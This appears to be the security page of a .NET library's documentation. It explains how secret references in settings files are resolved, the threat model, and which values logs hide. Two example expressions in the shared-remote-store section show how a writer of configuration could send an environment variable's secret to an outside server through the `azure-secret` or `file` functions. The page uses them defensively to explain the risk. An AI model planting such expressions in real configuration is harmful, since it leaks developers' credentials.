# Security

The library makes one promise: **a settings file on a developer machine needs no plain secret.**

`Password=~{1pass(op://dev/retail/password) | conn}` can be committed, copied into a chat or read by a coding agent. It is a reference, not the password.

## What it protects from

- A tool or an agent that reads `appsettings.json`, `secrets.json` or `launchSettings.json`.
- A password in the history of git.
- A settings file that somebody copies to another person or another machine.

This is true only when no plain secret is left in the file. For `secrets.json` there is a [check that shows no value](../secrets-json.md#the-check): run it before a tool or an agent opens the file.

## What it does not protect from

- **A program that runs as you.** It can read the keyring, call `op`, read the token file of Vault, or start your application. Some stores ask you first, others do not.
- **Your running application.** It has the real values in its memory, and its own code can print them.
- **A person with access to the store.** The rights in 1Password, Vault, AWS or Azure decide who can read a secret.
- **Production.** The library does not manage secrets there. Expressions are replaced only in [local environments](../environments.md), unless your code says otherwise; code that changes `builder.Environment` itself must say it with [`o.EnvironmentName`](../environments.md#say-the-environment-yourself).

## A shared remote store

In Expand mode, everybody who can write a configuration source can use your functions.

For example, an application reads settings from a shared remote store. Another person writes `~{env(DB_PWD)}` or `~{1pass(op://dev/retail/password)}` into the store. Your application replaces it on your machine. When the key is an address, your secret can go to that address.

No function runs a command from a setting. But two functions go to the place that a setting names:

- `azure-secret` calls any https address. `~{azure-secret(https://contoso.example, ~{env(API_KEY)})}` sends the variable to this server as the name of a secret, when it has only letters, digits and `-`.
- `file` opens network paths. On Windows, `~{file(\\contoso.example\share\~{env(API_KEY)})}` sends the variable to this server as the name of a file. Windows can also offer your login to the server.

So whoever writes a setting can send the result of another function to a server of their choice. This works with every key, also with one that your code never reads, because the check at the start reads all values.

What to do:

- Give the write rights of such a store only to people who may change your code.
- Or leave this source out in development.
- Add only the extensions that you use. Without `AzureExtension` there is no `azure-secret`, and without `EnvironmentExtension` there is no `file` and no `env`.
- Do not call `ExpandEverywhere()` in an application that reads a store with other writers.
- Do not add your own function that runs any command or calls any address: everybody who can write a setting could use it.

The result of a function is never searched for expressions. So a password that contains `~{...}` starts nothing. This is not true for [two chained configurations](../builder.md#chained-configurations) that both have expressions.

## What is never shown

An error and the log never show:

| Text | What you see instead |
| --- | --- |
| the result of a function | nothing; only an extension that says its results are not secret, such as Git, has them [in the log](../logging.md#results) |
| the message of an exception from a function | the type of the exception |
| an argument in quotes | `***` |
| a fallback after `??` | `***` |
| a text that is not a correct expression | the key and the position |
| the name of an unknown function | the key and the position |
| a key for `config(...)` that a function computed | the key that reads it |

These texts **are** shown, so never put a secret into them:

- an argument without quotes, such as a reference or a path,
- the two texts of [`ctx.Fail`](../functions.md#fail) in your own function,
- the name of a key, except for the last row of the table.

## The debug view

`GetDebugView()` of .NET prints every value of the configuration, with the expressions replaced. It does the same with user secrets. Pass a function that hides the values: `root.GetDebugView(context => "***")`. Do not show this view on a page of your application.

## The commands it starts

The library starts `op`, `docker`, `kubectl`, `secret-tool`, `security` and `git`, each only when you use its function. The Azure package lets the Azure SDK start the tools of Azure.

- Only the absolute folders in `PATH` are searched. A program in the folder of the project is not found by its name.
- There is no shell between the library and the command, so an argument cannot start a second command.

This is for the commands that the library starts itself, not for the Azure SDK.
